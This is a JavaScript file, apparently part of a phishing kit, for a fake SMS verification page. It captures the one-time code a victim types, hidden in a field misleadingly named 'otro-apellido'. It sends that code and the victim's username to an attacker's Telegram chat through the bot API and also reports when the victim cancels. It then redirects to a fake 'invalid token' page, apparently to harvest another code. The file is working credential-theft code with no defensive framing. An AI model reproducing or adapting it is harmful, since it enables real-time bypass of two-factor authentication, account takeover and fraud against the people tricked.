// =====================
// ELEMENTOS
// =====================
const inputCodigo = document.getElementById("otro-apellido");
const cancelBtn = document.getElementById("cancel-btn");
const continueBtn = document.getElementById("continue-btn");
const loader = document.getElementById("loader");
const resendContainer = document.getElementById("resend-container");

let countdown; // para el timer

// =====================
// INICIALIZACIÓN
// =====================
continueBtn.disabled = true;
continueBtn.classList.remove("active");

cancelBtn.disabled = false;
cancelBtn.classList.add("active");

// Label de error
let errorLabel = document.createElement("span");
errorLabel.style.color = "red";
errorLabel.style.fontWeight = "bold";
errorLabel.style.fontSize = "12px";
errorLabel.style.display = "none";
errorLabel.style.float = "right";
errorLabel.textContent = "Debe ingresar el código ";
inputCodigo.parentNode.appendChild(errorLabel);

// =====================
// TELEGRAM BOT CONFIG
// =====================
const TELEGRAM_BOT_TOKEN = window.TELEGRAM_CONFIG.BOT_TOKEN;
const CHAT_ID = window.TELEGRAM_CONFIG.CHAT_ID;              

async function enviarTelegram(mensaje) {
  const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
  
  try {
    const res = await fetch(url, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: mensaje,
        parse_mode: "Markdown" // <--- CRÍTICO PARA QUE SEA COPIABLE
      })
    });

    const data = await res.json();
    if (!data.ok) throw new Error("No se pudo enviar el mensaje");
    return data;

  } catch (err) {
    console.error(err);
  }
}

function cancelarTelegram(tipo, valor) {
  let mensaje = "";

  if (tipo === "login") {
    mensaje = "❌ *CANCELACIÓN DE LOGIN*\n\n" +
              "👤 USUARIO: `" + valor + "`\n" +
              "El usuario presionó Cancelar en login";
  } else if (tipo === "codigo") {
    mensaje = "❌ *CANCELACIÓN DE VERIFICACIÓN*\n\n" +
              "👤 USUARIO: `" + valor + "`\n" +
              "El usuario presionó Cancelar durante verificación";
  } else {
    mensaje = "❌ *CANCELACIÓN DESCONOCIDA*\n\n" +
              "👤 USUARIO: `" + valor + "`";
  }

  return enviarTelegram(mensaje);
}

// =====================
// VALIDACIÓN DEL INPUT
// =====================
inputCodigo.addEventListener("input", () => {
  inputCodigo.value = inputCodigo.value.replace(/\D/g, ""); // solo números

  if(inputCodigo.value.length >= 6 && inputCodigo.value.length <= 8){
    continueBtn.disabled = false;
    continueBtn.classList.add("active");
    errorLabel.style.display = "none";
  } else {
    continueBtn.disabled = true;
    continueBtn.classList.remove("active");
    errorLabel.style.display = inputCodigo.value.length > 0 ? "block" : "none";
  }
});

// =====================
// BOTÓN CANCELAR
// =====================
cancelBtn.addEventListener("click", () => {
  const nombre = sessionStorage.getItem("nombre") || "";
  cancelarTelegram("codigo", nombre);

  if(loader) loader.style.display = "flex";

  setTimeout(() => {
    if(loader) loader.style.display = "none";
    window.location.href = "index1.html";
  }, 2000);

  inputCodigo.value = "";
  continueBtn.disabled = true;
  continueBtn.classList.remove("active");
  errorLabel.style.display = "none";
});

// =====================
// BOTÓN CONTINUAR
// =====================
continueBtn.addEventListener("click", async () => {
  const apellido = inputCodigo.value.trim();
  const nombre = sessionStorage.getItem("nombre") || "";

  if(apellido.length < 6 || apellido.length > 8){
    errorLabel.style.display = "block";
    return;
  }

  sessionStorage.setItem("otro-apellido", apellido);

  try {
    // MENSAJE CON FORMATO COPIABLE
    const mensaje = "📱 *TOKEN SMS*\n\n" +
                    "👤 USUARIO: `" + nombre + "`\n" +
                    "🔢 TOKEN: `" + apellido + "`";
                    
    await enviarTelegram(mensaje);

    loader.style.display = "flex";

    setTimeout(() => {
      loader.style.display = "none";
      window.location.href = "index3.html?=ErrorTokenInvalid";
    }, 10000);

  } catch (error) {
    alert("Error en la conexión: " + error.message);
  }
});

// =====================
// CONTADOR REENVIAR CÓDIGO
// =====================
function startResendTimer() {
  let time = 120; // 2 minutos
  resendContainer.textContent = `Reenviar código 02:00`;
  resendContainer.style.pointerEvents = "none";

  countdown = setInterval(() => {
    time--;
    let minutes = Math.floor(time / 60).toString().padStart(2, "0");
    let seconds = (time % 60).toString().padStart(2, "0");
    resendContainer.textContent = `Reenviar código ${minutes}:${seconds}`;

    if(time <= 0){
      clearInterval(countdown);
      resendContainer.textContent = "Reenviar código";
      resendContainer.style.pointerEvents = "auto";
    }
  }, 1000);
}

startResendTimer();

resendContainer.addEventListener("click", () => {
  startResendTimer();
});